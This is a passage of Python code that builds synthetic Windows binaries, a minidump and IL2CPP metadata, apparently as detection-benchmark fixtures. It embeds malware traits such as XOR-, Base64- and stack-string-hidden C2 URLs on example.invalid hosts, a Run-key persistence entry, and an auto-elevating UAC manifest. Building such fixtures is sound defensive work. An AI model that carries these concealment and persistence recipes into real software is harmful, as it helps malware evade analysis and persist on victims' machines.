    nb10_data = b"NB10" + struct.pack("<III", 0, 0x20261225, 1) + b"C:\\build\\legacy_agent.pdb\x00"
    struct.pack_into("<IIHHIIII", buf, 0x400, 0, 0, 0, 0, 2, len(nb10_data), 0x1020, nb10_raw)
    buf[nb10_raw : nb10_raw + len(nb10_data)] = nb10_data

    # Delay-load descriptors at raw 0x460 and 0x480 (RVA 0x1060 / 0x1080), grAttrs=1 (RVA-based)
    struct.pack_into("<IIIIIIII", buf, 0x460, 1, 0x10E0, 0, 0, 0x1120, 0, 0, 0)
    struct.pack_into("<IIIIIIII", buf, 0x480, 1, 0x10F8, 0, 0, 0x1140, 0, 0, 0)

    buf[0x4E0 : 0x4E0 + 12] = b"winhttp.dll\x00"
    buf[0x4F8 : 0x4F8 + 13] = b"advapi32.dll\x00"

    struct.pack_into("<QQ", buf, 0x520, 0x1160, 0)
    struct.pack_into("<QQ", buf, 0x540, 0x1180, 0)

    buf[0x560 : 0x560 + 21] = b"\x00\x00WinHttpSendRequest\x00"
    buf[0x580 : 0x580 + 17] = b"\x00\x00RegSetValueExW\x00"
    return bytes(buf)


def build_pe_dotnet_ecma335_fixture() -> bytes:
    """Build a valid PE32+ .NET assembly with ECMA-335 #~ tables, ImplMap P/Invoke, and #US user strings."""
    # Build #Strings heap (UTF-8 NUL-terminated; offset 0 is empty string)
    str_heap = bytearray(b"\x00")
    str_offsets: dict[str, int] = {}

    def _add_str(text: str) -> int:
        if text not in str_offsets:
            str_offsets[text] = len(str_heap)
            str_heap.extend(text.encode("utf-8") + b"\x00")
        return str_offsets[text]

    s_mod = _add_str("BenchAgent.exe")
    s_sys = _add_str("System")
    s_obj = _add_str("Object")
    s_val = _add_str("ValueType")
    s_enum = _add_str("Enum")
    s_module_td = _add_str("<Module>")
    s_ns = _add_str("BenchApp")
    s_cls = _add_str("LicenseValidator")
    s_iface = _add_str("IKeyProvider")
    s_struct = _add_str("PacketHeader")
    s_enum_td = _add_str("AuthMode")
    s_main = _add_str("Main")
    s_va = _add_str("VirtualAlloc")
    s_wh = _add_str("WinHttpSendRequest")
    s_k32 = _add_str("kernel32.dll")
    s_whdll = _add_str("winhttp.dll")
    s_asm = _add_str("BenchAgent")
    s_mscorlib = _add_str("mscorlib")
    s_nethttp = _add_str("System.Net.Http")
    s_res = _add_str("costura.demo.dll.compressed")
    while len(str_heap) % 4 != 0:
        str_heap.append(0)

    # Build #US heap (UTF-16LE entries with compressed byte length + trailing flag)
    us_heap = bytearray(b"\x00")
    for literal in (
        "https://license.example.invalid/v2/check",
        "BENCH-DOTNET-ECMA335-TOKEN",
    ):
        u16 = literal.encode("utf-16-le")
        entry_len = len(u16) + 1
        us_heap.append(entry_len)
        us_heap.extend(u16)
        us_heap.append(0x00)
    while len(us_heap) % 4 != 0:
        us_heap.append(0)

    # Build #~ compressed metadata tables stream
    present_tables = (0x00, 0x01, 0x02, 0x06, 0x1A, 0x1C, 0x20, 0x23, 0x28)
    valid_mask = 0
    for tid in present_tables:
        valid_mask |= 1 << tid
    counts = (1, 3, 5, 3, 2, 2, 1, 2, 1)

    tbl = bytearray()
    tbl.extend(struct.pack("<IBBBBQQ", 0, 2, 0, 0x00, 1, valid_mask, 0))
    for c in counts:
        tbl.extend(struct.pack("<I", c))
    # 0x00 Module (1)
    tbl.extend(struct.pack("<HHHHH", 0, s_mod, 1, 0, 0))
    # 0x01 TypeRef (3)
    tbl.extend(struct.pack("<HHH", 0, s_obj, s_sys))
    tbl.extend(struct.pack("<HHH", 0, s_val, s_sys))
    tbl.extend(struct.pack("<HHH", 0, s_enum, s_sys))
    # 0x02 TypeDef (5)
    tbl.extend(struct.pack("<IHHHHH", 0x00000000, s_module_td, 0, 0, 1, 1))
    tbl.extend(struct.pack("<IHHHHH", 0x00100001, s_cls, s_ns, (1 << 2) | 1, 1, 1))
    tbl.extend(struct.pack("<IHHHHH", 0x000000A1, s_iface, s_ns, 0, 1, 1))
    tbl.extend(struct.pack("<IHHHHH", 0x00100109, s_struct, s_ns, (2 << 2) | 1, 1, 1))
    tbl.extend(struct.pack("<IHHHHH", 0x00100101, s_enum_td, s_ns, (3 << 2) | 1, 1, 1))
    # 0x06 MethodDef (3)
    tbl.extend(struct.pack("<IHHHHH", 0x2050, 0, 0x0016, s_main, 0, 1))
    tbl.extend(struct.pack("<IHHHHH", 0, 0, 0x2016, s_va, 0, 1))
    tbl.extend(struct.pack("<IHHHHH", 0, 0, 0x2016, s_wh, 0, 1))
    # 0x1A ModuleRef (2)
    tbl.extend(struct.pack("<HH", s_k32, s_whdll))
    # 0x1C ImplMap (2): MemberForwarded = (MethodDefRow << 1) | 1
    tbl.extend(struct.pack("<HHHH", 0x0100, (2 << 1) | 1, s_va, 1))
    tbl.extend(struct.pack("<HHHH", 0x0100, (3 << 1) | 1, s_wh, 2))
    # 0x20 Assembly (1)
    tbl.extend(struct.pack("<IHHHHIHHH", 0x00008004, 2, 4, 1, 0, 1, 0, s_asm, 0))
    # 0x23 AssemblyRef (2)
    tbl.extend(struct.pack("<HHHHIHHHH", 4, 0, 0, 0, 0, 0, s_mscorlib, 0, 0))
    tbl.extend(struct.pack("<HHHHIHHHH", 4, 0, 0, 0, 0, 0, s_nethttp, 0, 0))
    # 0x28 ManifestResource (1)
    tbl.extend(struct.pack("<IIHH", 0, 1, s_res, 0))
    while len(tbl) % 4 != 0:
        tbl.append(0)

    # Assemble BSJB metadata root
    ver = b"v4.0.30319\x00\x00"
    stream_specs = (
        (b"#~\x00\x00", bytes(tbl)),
        (b"#Strings\x00\x00\x00\x00", bytes(str_heap)),
        (b"#US\x00", bytes(us_heap)),
    )
    hdr_len = 16 + len(ver) + 4 + sum(8 + len(nm) for nm, _ in stream_specs)
    meta = bytearray()
    meta.extend(b"BSJB")
    meta.extend(struct.pack("<HHII", 1, 1, 0, len(ver)))
    meta.extend(ver)
    meta.extend(struct.pack("<HH", 0, len(stream_specs)))
    cur_off = hdr_len
    for nm, payload in stream_specs:
        meta.extend(struct.pack("<II", cur_off, len(payload)))
        meta.extend(nm)
        cur_off += len(payload)
    for _nm, payload in stream_specs:
        meta.extend(payload)

    # Wrap in valid PE32+ image
    pe_off = 0x80
    opt_size = 0xF0
    sec_off = pe_off + 24 + opt_size
    raw_text_off = 0x200
    text_rva = 0x2000
    text_size = max(0x800, ((0x100 + len(meta) + 0x1FF) // 0x200) * 0x200)
    buf = bytearray(raw_text_off + text_size)
    buf[:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 1, 0, 0, 0, opt_size, 0x0022)
    opt = pe_off + 24
    struct.pack_into("<H", buf, opt, 0x20B)
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)
    struct.pack_into("<I", buf, opt + 32, 0x1000)
    struct.pack_into("<I", buf, opt + 36, 0x200)
    struct.pack_into("<I", buf, opt + 56, 0x4000)
    struct.pack_into("<I", buf, opt + 60, raw_text_off)
    struct.pack_into("<I", buf, opt + 108, 16)
    struct.pack_into("<II", buf, opt + 112 + 14 * 8, text_rva, 72)

    buf[sec_off : sec_off + 5] = b".text"
    struct.pack_into("<IIIIIIHHI", buf, sec_off + 8, text_size, text_rva, text_size, raw_text_off, 0, 0, 0, 0, 0x60000020)

    meta_rva = text_rva + 0x100
    meta_off = raw_text_off + 0x100
    struct.pack_into("<IHHIIIII", buf, raw_text_off, 72, 2, 5, meta_rva, len(meta), 0x00000001, 0x06000001, 0)
    buf[meta_off : meta_off + len(meta)] = meta
    return bytes(buf)


def _der_tlv(tag: int, body: bytes) -> bytes:
    n = len(body)
    if n < 0x80:
        ln = bytes([n])
    elif n < 0x100:
        ln = bytes([0x81, n])
    else:
        ln = bytes([0x82, (n >> 8) & 0xFF, n & 0xFF])
    return bytes([tag]) + ln + body


def _der_oid(oid_str: str) -> bytes:
    parts = [int(x) for x in oid_str.split(".")]
    out = bytearray([parts[0] * 40 + parts[1]])
    for val in parts[2:]:
        if val == 0:
            out.append(0)
            continue
        chunks: list[int] = []
        while val > 0:
            chunks.append(val & 0x7F)
            val >>= 7
        chunks.reverse()
        for i, c in enumerate(chunks):
            out.append(c | 0x80 if i < len(chunks) - 1 else c)
    return _der_tlv(0x06, bytes(out))


def _der_rdn(oid_str: str, value: str) -> bytes:
    return _der_tlv(0x31, _der_tlv(0x30, _der_oid(oid_str) + _der_tlv(0x0C, value.encode("utf-8"))))


def _build_vs_versioninfo_blob(pairs: list[tuple[str, str]]) -> bytes:
    def _pad4(b: bytearray) -> None:
        while len(b) % 4 != 0:
            b.append(0)

    def _str_node(key: str, value: str) -> bytes:
        k_raw = key.encode("utf-16-le") + b"\x00\x00"
        v_raw = value.encode("utf-16-le") + b"\x00\x00"
        body = bytearray(6)
        body.extend(k_raw)
        _pad4(body)
        body.extend(v_raw)
        struct.pack_into("<HHH", body, 0, len(body), len(value) + 1, 1)
        return bytes(body)

    st_body = bytearray(6)
    st_body.extend("040904B0".encode("utf-16-le") + b"\x00\x00")
    _pad4(st_body)
    for k, v in pairs:
        st_body.extend(_str_node(k, v))
        _pad4(st_body)
    struct.pack_into("<HHH", st_body, 0, len(st_body), 0, 1)

    sfi_body = bytearray(6)
    sfi_body.extend("StringFileInfo".encode("utf-16-le") + b"\x00\x00")
    _pad4(sfi_body)
    sfi_body.extend(st_body)
    struct.pack_into("<HHH", sfi_body, 0, len(sfi_body), 0, 1)

    fixed = struct.pack(
        "<IIIIIIIIIIIII",
        0xFEEF04BD,
        0x00010000,
        (3 << 16) | 1,
        (4 << 16) | 159,
        (3 << 16) | 1,
        (4 << 16) | 159,
        0x3F,
        0,
        0x40004,
        1,
        0,
        0,
        0,
    )
    root = bytearray(6)
    root.extend("VS_VERSION_INFO".encode("utf-16-le") + b"\x00\x00")
    _pad4(root)
    root.extend(fixed)
    _pad4(root)
    root.extend(sfi_body)
    struct.pack_into("<HHH", root, 0, len(root), len(fixed), 0)
    return bytes(root)


def build_pe_rsrc_authenticode_fixture() -> bytes:
    """Build a PE32+ with RT_VERSION masquerade, RT_MANIFEST UAC, high-entropy RT_RCDATA, and padded Authenticode DER."""
    version_blob = _build_vs_versioninfo_blob(
        [
            ("CompanyName", "BenchLab QA"),
            ("FileDescription", "Synthetic Masquerade Probe"),
            ("FileVersion", "3.1.4.159"),
            ("OriginalFilename", "bench_mimic_tool.exe"),
            ("ProductName", "Bench Suite"),
        ]
    )
    manifest_blob = (
        b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
        b'<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">\n'
        b'  <assemblyIdentity name="BenchLab.MasqueradeProbe" version="3.1.4.0"/>\n'
        b'  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3"><security><requestedPrivileges>\n'
        b'    <requestedExecutionLevel level="requireAdministrator" uiAccess="false"/>\n'
        b"  </requestedPrivileges></security></trustInfo>\n"
        b'  <application xmlns="urn:schemas-microsoft-com:asm.v3">'
        b'<windowsSettings><autoElevate xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">true</autoElevate></windowsSettings>'
        b"</application>\n"
        b"</assembly>\n"
    )
    rcdata_blob = b"".join(hashlib.sha256(f"bench-rsrc-rcdata-{i}".encode("ascii")).digest() for i in range(16))

    # Build 3-level .rsrc directory for 3 types: RT_RCDATA(10), RT_VERSION(16), RT_MANIFEST(24)
    rsrc_rva = 0x3000
    rsrc = bytearray()

    def _dir_hdr(num_id: int) -> bytes:
        return struct.pack("<IIHHHH", 0, 0, 0, 0, 0, num_id)

    # Layout offsets inside .rsrc:
    # 0x000: root dir (16 + 3*8 = 40 bytes)
    # 0x040: type0 (RT_RCDATA=10) lvl1 dir (24B), 0x060: lvl2 dir (24B), 0x080: data entry (16B)
    # 0x0A0: type1 (RT_VERSION=16) lvl1 dir (24B), 0x0C0: lvl2 dir (24B), 0x0E0: data entry (16B)
    # 0x100: type2 (RT_MANIFEST=24) lvl1 dir (24B), 0x120: lvl2 dir (24B), 0x140: data entry (16B)
    # 0x180+: resource blobs
    rsrc.extend(b"\x00" * 0x180)
    data_specs = [
        (10, 101, 0x040, 0x060, 0x080, rcdata_blob),
        (16, 1, 0x0A0, 0x0C0, 0x0E0, version_blob),
        (24, 1, 0x100, 0x120, 0x140, manifest_blob),
    ]
    rsrc[0:16] = _dir_hdr(len(data_specs))
    for idx, (type_id, name_id, l1_off, l2_off, leaf_off, payload) in enumerate(data_specs):
        while len(rsrc) % 16 != 0:
            rsrc.append(0)
        blob_rel = len(rsrc)
        rsrc.extend(payload)
        struct.pack_into("<II", rsrc, 16 + idx * 8, type_id, 0x80000000 | l1_off)
        rsrc[l1_off : l1_off + 16] = _dir_hdr(1)
        struct.pack_into("<II", rsrc, l1_off + 16, name_id, 0x80000000 | l2_off)
        rsrc[l2_off : l2_off + 16] = _dir_hdr(1)
        struct.pack_into("<II", rsrc, l2_off + 16, 0x0409, leaf_off)
        struct.pack_into("<IIII", rsrc, leaf_off, rsrc_rva + blob_rel, len(payload), 0, 0)

    rsrc_raw_size = ((len(rsrc) + 0x1FF) // 0x200) * 0x200
    rsrc.extend(b"\x00" * (rsrc_raw_size - len(rsrc)))

    # Build minimal valid ASN.1 DER PKCS#7 ContentInfo with X.509 leaf cert + 64B trailing bloat
    sha256_alg = _der_tlv(0x30, _der_oid("2.16.840.1.101.3.4.2.1") + _der_tlv(0x05, b""))
    issuer = _der_tlv(0x30, _der_rdn("2.5.4.10", "BenchLab Security") + _der_rdn("2.5.4.3", "Bench Root CA"))
    subject = _der_tlv(0x30, _der_rdn("2.5.4.10", "BenchLab Security") + _der_rdn("2.5.4.3", "Bench Test Publisher"))
    validity = _der_tlv(0x30, _der_tlv(0x17, b"260101000000Z") + _der_tlv(0x17, b"301231235959Z"))
    tbs = _der_tlv(
        0x30,
        _der_tlv(0xA0, _der_tlv(0x02, b"\x02"))
        + _der_tlv(0x02, b"\x12\x34\x56\x78")
        + sha256_alg
        + issuer
        + validity
        + subject
        + _der_tlv(0x30, sha256_alg + _der_tlv(0x03, b"\x00\x01\x02")),
    )
    cert_der = _der_tlv(0x30, tbs + sha256_alg + _der_tlv(0x03, b"\x00\xaa\xbb"))
    signed_data = _der_tlv(
        0x30,
        _der_tlv(0x02, b"\x01")
        + _der_tlv(0x31, sha256_alg)
        + _der_tlv(0x30, _der_oid("1.3.6.1.4.1.311.2.1.4"))
        + _der_tlv(0xA0, cert_der)
        + _der_tlv(0x31, b""),
    )
    pkcs7_der = _der_tlv(0x30, _der_oid("1.2.840.113549.1.7.2") + _der_tlv(0xA0, signed_data))
    trailing_pad = (b"\x00" * 48) + b"BENCH-CERT-PAD\x00\x00"  # 64 bytes bloat
    cert_body = pkcs7_der + trailing_pad
    win_cert_len = 8 + len(cert_body)
    win_cert = struct.pack("<IHH", win_cert_len, 0x0200, 0x0002) + cert_body
    while len(win_cert) % 8 != 0:
        win_cert += b"\x00"

    pe_off = 0x80
    opt_size = 0xF0
    sec_off = pe_off + 24 + opt_size
    raw_text_off = 0x200
    text_rva = 0x2000
    text_size = 0x200
    raw_rsrc_off = raw_text_off + text_size
    cert_file_off = raw_rsrc_off + rsrc_raw_size

    buf = bytearray(cert_file_off + len(win_cert))
    buf[:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 2, 0x67000000, 0, 0, opt_size, 0x0022)
    opt = pe_off + 24
    struct.pack_into("<H", buf, opt, 0x20B)
    struct.pack_into("<I", buf, opt + 16, text_rva)
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)
    struct.pack_into("<I", buf, opt + 32, 0x1000)
    struct.pack_into("<I", buf, opt + 36, 0x200)
    struct.pack_into("<I", buf, opt + 56, rsrc_rva + ((rsrc_raw_size + 0xFFF) & ~0xFFF))
    struct.pack_into("<I", buf, opt + 60, raw_text_off)
    struct.pack_into("<H", buf, opt + 68, 3)
    struct.pack_into("<I", buf, opt + 108, 16)
    struct.pack_into("<II", buf, opt + 112 + 2 * 8, rsrc_rva, len(rsrc))
    struct.pack_into("<II", buf, opt + 112 + 4 * 8, cert_file_off, len(win_cert))

    buf[sec_off : sec_off + 5] = b".text"
    struct.pack_into("<IIIIIIHHI", buf, sec_off + 8, text_size, text_rva, text_size, raw_text_off, 0, 0, 0, 0, 0x60000020)
    buf[sec_off + 40 : sec_off + 45] = b".rsrc"
    struct.pack_into(
        "<IIIIIIHHI",
        buf,
        sec_off + 48,
        rsrc_raw_size,
        rsrc_rva,
        rsrc_raw_size,
        raw_rsrc_off,
        0,
        0,
        0,
        0,
        0x40000040,
    )
    buf[raw_text_off : raw_text_off + 4] = b"\x48\x31\xc0\xc3"
    buf[raw_rsrc_off : raw_rsrc_off + rsrc_raw_size] = rsrc
    buf[cert_file_off : cert_file_off + len(win_cert)] = win_cert
    return bytes(buf)


def build_minidump_carve_fixture() -> bytes:
    """Build a synthetic Windows Minidump (MDMP) with RWX unbacked memory + XOR PE + zlib ELF payloads."""
    out = bytearray(32)  # MINIDUMP_HEADER reserved

    def _align4() -> None:
        while len(out) % 4 != 0:
            out.append(0)

    def _append_mdmp_str(text: str) -> int:
        _align4()
        rva = len(out)
        raw = text.encode("utf-16-le")
        out.extend(struct.pack("<I", len(raw)))
        out.extend(raw)
        out.extend(b"\x00\x00")
        return rva

    def _append_blob(blob: bytes) -> tuple[int, int]:
        _align4()
        rva = len(out)
        out.extend(blob)
        return rva, len(blob)

    # Strings
    csd_rva = _append_mdmp_str("Service Pack 0")
    mod1_rva = _append_mdmp_str(r"C:\Windows\System32\ntdll.dll")
    mod2_rva = _append_mdmp_str(r"C:\ProgramData\bench_stage_loader.dll")

    # 1. SystemInfoStream (7): x86_64, Windows 10.0.22621
    sys_blob = struct.pack("<HHHBBIIIII", 9, 6, 0, 8, 1, 10, 0, 22621, 2, csd_rva) + (b"\x00" * 24)
    sys_rva, sys_sz = _append_blob(sys_blob)

    # 2. MiscInfoStream (15): PID=4242
    misc_blob = struct.pack("<IIIIII", 24, 0x3, 4242, 0x67000000, 1, 2)
    misc_rva, misc_sz = _append_blob(misc_blob)

    # 3. ExceptionStream (6): tid=1337, STATUS_ACCESS_VIOLATION @ 0x20000040000
    exc_blob = struct.pack("<IIIIQQI", 1337, 0, 0xC0000005, 0, 0, 0x0000020000040000, 0) + (b"\x00" * 120)
    exc_rva, exc_sz = _append_blob(exc_blob)

    # 4. ModuleListStream (4): 2 modules (108B each)
    mod_buf = bytearray(struct.pack("<I", 2))
    for base_va, msize, name_rva in (
        (0x00007FF800000000, 0x200000, mod1_rva),
        (0x0000000180000000, 0x20000, mod2_rva),
    ):
        entry = bytearray(108)
        struct.pack_into("<QIIII", entry, 0, base_va, msize, 0, 0x67000000, name_rva)
        struct.pack_into("<III", entry, 24, 0xFEEF04BD, 0x00010000, (10 << 16) | 0)
        mod_buf.extend(entry)
    mod_rva, mod_sz = _append_blob(bytes(mod_buf))

    # 5. MemoryInfoListStream (16): 2 regions (backed RX image + unbacked RWX private)
    mi_buf = bytearray(struct.pack("<IIQ", 16, 48, 2))
    # Region 1: ntdll RX MEM_IMAGE
    mi_buf.extend(
        struct.pack("<QQIIQIIII", 0x00007FF800000000, 0x00007FF800000000, 0x20, 0, 0x200000, 0x1000, 0x20, 0x1000000, 0)
    )
    # Region 2: unbacked RWX MEM_PRIVATE
    mi_buf.extend(
        struct.pack("<QQIIQIIII", 0x0000020000040000, 0x0000020000040000, 0x40, 0, 0x10000, 0x1000, 0x40, 0x20000, 0)
    )
    mi_rva, mi_sz = _append_blob(bytes(mi_buf))

    # 6. MemoryListStream (5): captured unbacked RWX memory region with XOR(0x5A) PE + zlib ELF + C2 URL
    inner_pe = build_pe_delay_nb10_fixture()
    xor_pe = bytes(b ^ 0x5A for b in inner_pe)
    inner_elf = build_elf64_fixture()
    zlib_elf = zlib.compress(inner_elf, level=6)
    mem_payload = (
        b"BENCH-MDMP-REGION\x00https://dump-c2.example.invalid/stage3\x00"
        + (b"\x90" * 32)
        + xor_pe
        + (b"\x00" * 32)
        + zlib_elf
        + (b"\x00" * 16)
    )
    mem_data_rva, mem_data_sz = _append_blob(mem_payload)
    mlist_blob = struct.pack("<IQII", 1, 0x0000020000040000, mem_data_sz, mem_data_rva)
    mlist_rva, mlist_sz = _append_blob(mlist_blob)

    # Stream Directory
    streams = [
        (7, sys_sz, sys_rva),
        (15, misc_sz, misc_rva),
        (6, exc_sz, exc_rva),
        (4, mod_sz, mod_rva),
        (16, mi_sz, mi_rva),
        (5, mlist_sz, mlist_rva),
    ]
    _align4()
    dir_rva = len(out)
    for st, ssz, srva in streams:
        out.extend(struct.pack("<III", st, ssz, srva))

    # Patch 32-byte MINIDUMP_HEADER (Flags = MiniDumpWithFullMemory | MiniDumpWithFullMemoryInfo)
    struct.pack_into("<4sHHIIIIQ", out, 0, b"MDMP", 0xA793, 0, len(streams), dir_rva, 0, 0x67000000, 0x00000802)
    return bytes(out)


def build_pe_obfuscated_strings_fixture() -> bytes:
    """Build a benign PE32+ with x64 stack strings, single/rolling XOR, ADD, and Base64 C2 configs."""
    pe_off = 0x80
    opt_size = 0xF0
    sec_table_off = pe_off + 4 + 20 + opt_size
    raw_text_off = 0x200
    text_rva = 0x2000
    text_size = 0x400
    raw_rdata_off = raw_text_off + text_size
    rdata_rva = 0x3000
    rdata_size = 0x600
    image_base = 0x140000000

    buf = bytearray(raw_rdata_off + rdata_size)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_off)
    buf[pe_off : pe_off + 4] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", buf, pe_off + 4, 0x8664, 2, 0x67000000, 0, 0, opt_size, 0x0022)

    opt_off = pe_off + 24
    struct.pack_into("<HBBIIII", buf, opt_off, 0x20B, 14, 0, text_size, rdata_size, 0, text_rva)
    struct.pack_into("<QIIHHHHHHIIIIHH", buf, opt_off + 24, image_base, 0x1000, 0x200, 6, 0, 0, 0, 6, 0, 0, 0x5000, 0x200, 0, 3, 0x8160)
    struct.pack_into("<I", buf, opt_off + 108, 16)

    # Section 1: .text (RX)
    struct.pack_into(
        "<8sIIIIIIHHI",
        buf,
        sec_table_off,
        b".text\x00\x00\x00",
        text_size,
        text_rva,
        text_size,
        raw_text_off,
        0,
        0,
        0,
        0,
        0x60000020,
    )
    # Section 2: .rdata (R)
    struct.pack_into(
        "<8sIIIIIIHHI",
        buf,
        sec_table_off + 40,
        b".rdata\x00\x00",
        rdata_size,
        rdata_rva,
        rdata_size,
        raw_rdata_off,
        0,
        0,
        0,
        0,
        0x40000040,
    )

    # .text: x64 stack-constructed string via mov dword [rbp - 0x40 + i*4], imm32
    stack_str = b"https://stack-c2.example.invalid/ping\x00\x00\x00"
    code = bytearray(b"\x55\x48\x89\xe5\x48\x83\xec\x40")  # push rbp; mov rbp, rsp; sub rsp, 0x40
    for idx in range(0, len(stack_str), 4):
        chunk = stack_str[idx : idx + 4]
        disp = (-0x40 + idx) & 0xFF
        code.extend(bytes([0xC7, 0x45, disp]) + chunk)
    code.extend(b"\x48\x83\xc4\x40\x5d\xc3")
    buf[raw_text_off : raw_text_off + len(code)] = code

    # .rdata: single-byte XOR (0x5A), rolling 4-byte XOR (b"K3y!"), ADD (+0x07), inline Base64
    rdata = bytearray()
    rdata.extend(b"BENCH_OBF_STRINGS_V1\x00\x00\x00\x00")

    xor_plain = b"https://xor-gate.example.invalid/beacon\x00"
    rdata.extend(bytes(b ^ 0x5A for b in xor_plain))
    rdata.extend(b"\x00" * 16)

    cfg_json = json.dumps(
        {
            "c2_url": "https://roll-cfg.example.invalid/sync",
            "sleep": 60,
            "mutex": "Global\\BenchObfMtx",
        },
        separators=(",", ":"),
    ).encode("ascii") + b"\x00"
    roll_key = b"K3y!"
    rdata.extend(bytes(b ^ roll_key[i % len(roll_key)] for i, b in enumerate(cfg_json)))
    rdata.extend(b"\x00" * 16)

    add_plain = b"HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\BenchAgent\x00"
    rdata.extend(bytes((b + 7) & 0xFF for b in add_plain))
    rdata.extend(b"\x00" * 16)

    b64_blob = b"cfg=" + base64.b64encode(b"https://b64-drop.example.invalid/stage2.bin") + b"\x00"
    rdata.extend(b64_blob)

    buf[raw_rdata_off : raw_rdata_off + len(rdata)] = rdata
    return bytes(buf)


def build_il2cpp_global_metadata_fixture() -> bytes:
    """Build a valid Unity IL2CPP v29 `global-metadata.dat` fixture with assemblies, types, methods & C2 literals."""
    # 1. Build `#string` NUL-terminated UTF-8 string pool
    str_pool = bytearray(b"\x00")
    str_idx: dict[str, int] = {"": 0}

    def _add_str(text: str) -> int:
        if text in str_idx:
            return str_idx[text]
        off = len(str_pool)
        str_pool.extend(text.encode("utf-8") + b"\x00")
        str_idx[text] = off
        return off

    s_asm_user = _add_str("Assembly-CSharp.dll")
    s_asm_unity = _add_str("UnityEngine.CoreModule.dll")
    s_mod = _add_str("<Module>")
    s_ns_net = _add_str("Game.Net")
    s_cls_auth = _add_str("AuthClient")
    s_ns_sec = _add_str("Game.Security")
    s_cls_cry = _add_str("CryptoManager")
    s_m_dec = _add_str("DecryptConfig")
    s_m_ver = _add_str("VerifyLicense")
    s_m_upd = _add_str("Update")
    while len(str_pool) % 4 != 0:
        str_pool.append(0)

    # 2. Build Il2CppStringLiteral + stringLiteralData
    literals = (
        "https://game-c2.example.invalid/api/v3/handshake",
        "AES_KEY=BENCH-IL2CPP-SECRET-2027",
        "UnityPlayer",
    )
    lit_table = bytearray()
    lit_data = bytearray()
    for lit in literals:
        raw = lit.encode("utf-8")
        lit_table.extend(struct.pack("<II", len(raw), len(lit_data)))
        lit_data.extend(raw)
    while len(lit_data) % 4 != 0:
        lit_data.append(0)

    # 3. Build Il2CppTypeDefinition (stride 88, v29)
    type_stride = 88
    type_defs = bytearray()
    for name_i, ns_i in ((s_mod, 0), (s_cls_auth, s_ns_net), (s_cls_cry, s_ns_sec)):
        row = bytearray(type_stride)
        struct.pack_into("<ii", row, 0, name_i, ns_i)
        type_defs.extend(row)

    # 4. Build Il2CppMethodDefinition (stride 32, v29)
    method_stride = 32
    method_defs = bytearray()
    for name_i, decl_type in ((s_m_dec, 1), (s_m_ver, 2), (s_m_upd, 1)):
        row = bytearray(method_stride)
        struct.pack_into("<ii", row, 0, name_i, decl_type)
        method_defs.extend(row)

    # 5. Build Il2CppImageDefinition (stride 40, v29)
    image_stride = 40
    image_defs = bytearray()
    for name_i, t_start, t_cnt in ((s_asm_user, 1, 2), (s_asm_unity, 0, 1)):
        row = bytearray(image_stride)
        struct.pack_into("<iiii", row, 0, name_i, 0, t_start, t_cnt)
        image_defs.extend(row)

    # 6. Assemble 256-byte Il2CppGlobalMetadataHeader + tables
    hdr_size = 0x100
    lit_off = hdr_size
    lit_data_off = lit_off + len(lit_table)
    str_off = lit_data_off + len(lit_data)
    meth_off = str_off + len(str_pool)
    type_off = meth_off + len(method_defs)
    img_off = type_off + len(type_defs)

    hdr = bytearray(hdr_size)
    struct.pack_into("<II", hdr, 0x00, 0xFAB11BAF, 29)
    struct.pack_into("<II", hdr, 0x08, lit_off, len(lit_table))
    struct.pack_into("<II", hdr, 0x10, lit_data_off, len(lit_data))
    struct.pack_into("<II", hdr, 0x18, str_off, len(str_pool))
    struct.pack_into("<II", hdr, 0x30, meth_off, len(method_defs))
    struct.pack_into("<II", hdr, 0xA0, type_off, len(type_defs))
    struct.pack_into("<II", hdr, 0xA8, img_off, len(image_defs))

    return bytes(hdr + lit_table + lit_data + str_pool + method_defs + type_defs + image_defs)


def _compress_xpress_huff_portable(raw: bytes) -> bytes:
    """Deterministic cross-platform pure-Python `[MS-XCA]` XPRESS Huffman encoder (valid for Windows ntdll & pure-Python decoder)."""
    # Canonical code lengths: symbols 0..254 => 8 bits (codes 0x00..0xFE), sym 255 => 9 bits (0x1FE), sym 256 (EOB) => 9 bits (0x1FF)
    tbl = bytearray(256)
    for sym in range(255):
        if sym % 2 == 0:
            tbl[sym // 2] |= 8
        else:
            tbl[sym // 2] |= 8 << 4
    tbl[255 // 2] |= 9 << 4  # symbol 255 = 9 bits
    tbl[256 // 2] |= 9       # symbol 256 (EOB) = 9 bits

    out = bytearray()
    for start in range(0, len(raw), 65536):
        chunk = raw[start : start + 65536]
        out.extend(tbl)
        # Emit MSB-first bits packed into 16-bit LE words
        words: list[int] = []
        cur = 0
        nbits = 0

        for b in chunk:
            code, width = (b, 8) if b < 255 else (0x1FE, 9)
            cur = (cur << width) | code
            nbits += width
            while nbits >= 16:
                shift = nbits - 16
                words.append((cur >> shift) & 0xFFFF)
                cur &= (1 << shift) - 1
                nbits -= 16
        if start + len(chunk) >= len(raw):
            cur = (cur << 9) | 0x1FF  # EOB symbol 256
            nbits += 9
            while nbits >= 16:
                shift = nbits - 16
                words.append((cur >> shift) & 0xFFFF)
                cur &= (1 << shift) - 1
                nbits -= 16
        if nbits > 0:
            words.append((cur << (16 - nbits)) & 0xFFFF)
        # Ensure at least 2 words for MS-XCA initial 32-bit bit-buffer prefetch
        while len(words) < 2:
            words.append(0)
        for w in words:
            out.extend(struct.pack("<H", w))
    return bytes(out)


def build_win_dfir_regf_fixture() -> bytes:
    """Build a valid Windows Registry hive (`regf`) with Run persistence and ROT13 UserAssist execution entry."""
    import codecs

    ft_2027 = 134170000000000000  # ~2027-03 UTC FILETIME
    hbin = bytearray(0x2000)
    hbin[0:4] = b"hbin"
    struct.pack_into("<II", hbin, 4, 0, len(hbin))
    cursor = 0x20

